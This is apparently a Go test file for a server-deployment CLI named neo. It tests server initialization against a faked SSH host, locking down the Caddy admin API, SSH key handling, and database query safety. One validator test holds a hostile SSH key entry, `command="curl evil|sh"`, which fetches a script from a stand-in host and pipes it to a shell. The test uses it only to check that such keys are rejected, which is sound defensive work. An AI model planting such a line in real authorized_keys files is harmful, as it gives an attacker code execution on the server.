package commands

import (
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/spf13/cobra"
	"github.com/vxero/neo/internal/config"
	"github.com/vxero/neo/internal/ssh/sshtest"
)

// newSetupServer fakes an Ubuntu server for neo init. Docker is present only
// once $FAKE/docker-ok exists.
func newSetupServer(t *testing.T) *sshtest.Server {
	srv := sshtest.New(t)
	srv.Write("etc/os-release", "PRETTY_NAME=\"Ubuntu 24.04 LTS\"\nID=ubuntu\nVERSION_ID=\"24.04\"\n")
	srv.Write("etc/apt/apt.conf.d/keep", "")
	srv.Install("docker", `
[ -e "$FAKE/docker-ok" ] || { echo "docker: not found" >&2; exit 127; }
printf '%s\n' "$*" >> "$FAKE/docker.log"
case "$1" in
--version) echo "Docker version 28.0.0, build abc" ;;
ps) cat "$FAKE/containers" 2>/dev/null ;;
inspect) echo true ;;
esac
exit 0`)
	srv.Install("curl", `
case "$*" in
*/config/admin/listen*)
	case "$*" in *PATCH*) cat > "$FAKE/admin"; printf '\n200' ;; *) cat "$FAKE/admin" 2>/dev/null || printf '"localhost:2019"'; printf '\n200' ;; esac ;;
*get.docker.com*) [ -e "$FAKE/docker-host-down" ] || echo ': > "$FAKE/docker-ok"' ;;
*) printf '{}\n200' ;;
esac`)
	srv.Install("apt-get", `printf '%s\n' "$*" >> "$FAKE/apt.log"; [ ! -e "$FAKE/apt-fails" ]`)
	srv.Install("swapon", `echo /swapfile`)
	srv.Install("usermod", `:`)
	srv.Install("ss", `:`)
	srv.Install("id", `echo 1000`)
	srv.Install("nsenter", `shift 3; exec "$@"`)
	return srv
}

func setup(t *testing.T, srv *sshtest.Server) error {
	t.Helper()
	exec := srv.Connect("deploy")
	cfg, err := config.Load()
	if err != nil {
		t.Fatal(err)
	}
	return setupServer(exec, cfg, "prod", "deploy@127.0.0.1", "")
}

func TestSetupServerFreshThenAgainKeepsApps(t *testing.T) {
	srv := newSetupServer(t)
	if err := setup(t, srv); err != nil {
		t.Fatalf("first run: %v", err)
	}
	if !strings.Contains(srv.Read("etc/neo/state.json"), `"initialized": true`) {
		t.Fatalf("no state written: %q", srv.Read("etc/neo/state.json"))
	}
	cfg, err := config.Load()
	if err != nil {
		t.Fatal(err)
	}
	if _, ok := cfg.Servers["prod"]; !ok {
		t.Error("server not saved to local config")
	}

	srv.Write("etc/neo/state.json", `{"initialized":true,"apps":{"shop":{"name":"shop"}}}`)
	srv.Write("containers", "neo-caddy\napp-shop\nsvc-mysql\n")
	srv.Write("docker.log", "")
	if err := setup(t, srv); err != nil {
		t.Fatalf("second run: %v", err)
	}
	if !strings.Contains(srv.Read("etc/neo/state.json"), "shop") {
		t.Error("running init again forgot a deployed app")
	}
	if strings.Contains(srv.Read("docker.log"), "stop ") {
		t.Errorf("running init again stopped neo's containers:\n%s", srv.Read("docker.log"))
	}
}

func TestSetupServerLocksExposedCaddyAdmin(t *testing.T) {
	srv := newSetupServer(t)
	srv.Write("admin", `"0.0.0.0:2019"`)
	if err := setup(t, srv); err != nil {
		t.Fatal(err)
	}
	if got := srv.Read("admin"); got != `"localhost:2019"` {
		t.Errorf("admin API listens on %s", got)
	}
}

func TestSetupServerStopsWhenDockerDidNotInstall(t *testing.T) {
	srv := newSetupServer(t)
	srv.Write("docker-host-down", "")
	err := setup(t, srv)
	if err == nil || !strings.Contains(err.Error(), "Docker did not install") {
		t.Fatalf("err = %v", err)
	}
	if srv.Read("etc/neo/state.json") != "" {
		t.Error("state written although setup failed")
	}
}

func TestSetupServerContinuesWhenPackageUpdateFails(t *testing.T) {
	srv := newSetupServer(t)
	srv.Write("apt-fails", "")
	if err := setup(t, srv); err != nil {
		t.Fatal(err)
	}
}

func TestForeignContainers(t *testing.T) {
	got := foreignContainers([]string{"neo-caddy", "app-shop", "svc-mysql", "nginx", "myapp-1"})
	if strings.Join(got, ",") != "nginx,myapp-1" {
		t.Errorf("got %v", got)
	}
}

func execute(args ...string) (*cobra.Command, error) {
	root := NewRootCmd("test")
	root.SetArgs(args)
	return root.ExecuteC()
}

func TestInitWithoutHostShowsAnExample(t *testing.T) {
	_, err := execute("init")
	if err == nil || !strings.Contains(err.Error(), "neo init root@") {
		t.Errorf("err = %v", err)
	}
}

// No command may ask for an email, account or key before it runs.
func TestCommandsRunWithoutActivation(t *testing.T) {
	t.Setenv("HOME", t.TempDir())
	if _, err := execute("servers"); err != nil {
		t.Errorf("neo servers: %v", err)
	}
	for _, args := range [][]string{{"activate"}, {"activate", "OLD-KEY"}, {"license", "status"}, {"plus", "deactivate"}} {
		if _, err := execute(args...); err != nil {
			t.Errorf("neo %v: %v", args, err)
		}
	}
}

func TestDeployFailsWithErrorBeforeConnecting(t *testing.T) {
	t.Setenv("HOME", t.TempDir())
	if _, err := execute("deploy", filepath.Join(t.TempDir(), "missing")); err == nil {
		t.Error("missing directory: expected an error so the exit code is non-zero")
	}
	if _, err := execute("deploy", t.TempDir()); err == nil || !strings.Contains(err.Error(), "Dockerfile") {
		t.Errorf("no Dockerfile: err = %v", err)
	}
}

func TestWantsStarRequest(t *testing.T) {
	for _, tt := range []struct {
		terminal bool
		ci       string
		want     bool
	}{{true, "", true}, {true, "false", true}, {true, "true", false}, {true, "1", false}, {false, "", false}} {
		if got := wantsStarRequest(tt.terminal, tt.ci); got != tt.want {
			t.Errorf("wantsStarRequest(%v, %q) = %v", tt.terminal, tt.ci, got)
		}
	}
}

func TestRemoveKeyCommand(t *testing.T) {
	const keep, drop = "ssh-ed25519 AAAAkeep me@laptop", "ssh-ed25519 AAAAdrop it's.*mine"
	for name, tt := range map[string]struct{ before, after string }{
		"one of two":   {keep + "\n" + drop + "\n", keep + "\n"},
		"the only one": {drop + "\n", ""},
	} {
		t.Run(name, func(t *testing.T) {
			srv := sshtest.New(t)
			srv.Write("home/.ssh/authorized_keys", tt.before)
			if err := srv.Connect("root").RunQuiet(removeKeyCommand(drop)); err != nil {
				t.Fatal(err)
			}
			if got := srv.Read("home/.ssh/authorized_keys"); got != tt.after {
				t.Errorf("got %q, want %q", got, tt.after)
			}
			info, err := os.Stat(filepath.Join(srv.Dir, "home/.ssh/authorized_keys"))
			if err != nil || info.Mode().Perm() != 0o600 {
				t.Errorf("mode = %v, err = %v", info.Mode(), err)
			}
		})
	}
}

func TestIsValidSSHPublicKey(t *testing.T) {
	const key = "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOMqqnkVzrm0SdG6UOoqKLsabgH5C9okWi0dh2l9GKJl me@laptop"
	for in, want := range map[string]bool{
		key:                                 true,
		key + "\n" + key:                    false,
		`command="curl evil|sh" ` + key:     false,
		"ssh-ed25519 not-base64":            false,
		"":                                  false,
		"-----BEGIN OPENSSH PRIVATE KEY---": false,
	} {
		if got := isValidSSHPublicKey(in); got != want {
			t.Errorf("isValidSSHPublicKey(%.60q) = %v, want %v", in, got, want)
		}
	}
}

func TestDBQueryKeepsPasswordOffCommandLine(t *testing.T) {
	const password = `SECRET'pa$$ "w`
	for _, dbType := range []string{"mysql", "mariadb", "postgres"} {
		t.Run(dbType, func(t *testing.T) {
			srv := sshtest.New(t)
			srv.Install("docker", `printf '%s\n' "$*" > "$FAKE/argv"; printenv "$3" > "$FAKE/pw"; printf 'id\n1\n'`)
			db := &dbConn{Container: "svc-db", Type: dbType, User: "u", Password: password, Database: "d"}
			headers, rows, err := execRemoteQuery(srv.Connect("root"), db, "SELECT id FROM t")
			if err != nil {
				t.Fatal(err)
			}
			if len(headers) != 1 || len(rows) != 1 {
				t.Errorf("headers %v rows %v", headers, rows)
			}
			if got := srv.Read("pw"); got != password+"\n" {
				t.Errorf("client got password %q", got)
			}
			if strings.Contains(srv.Commands()+srv.Read("argv"), "SECRET") {
				t.Error("password visible on the command line")
			}
		})
	}
}

func TestDBQueriesQuoteTableNames(t *testing.T) {
	const name = "a`b\"c'd"
	for _, tt := range []struct{ got, want string }{
		{dbBrowseQuery("mysql", name), "SELECT * FROM `a``b\"c'd` LIMIT 100"},
		{dbBrowseQuery("postgres", name), "SELECT * FROM \"a`b\"\"c'd\" LIMIT 100"},
		{dbDescribeQuery("mysql", name), "SHOW COLUMNS FROM `a``b\"c'd`"},
	} {
		if tt.got != tt.want {
			t.Errorf("got %s\nwant %s", tt.got, tt.want)
		}
	}
	if got := dbDescribeQuery("postgres", name); !strings.Contains(got, "table_name = 'a`b\"c''d'") {
		t.Errorf("postgres describe: %s", got)
	}
}
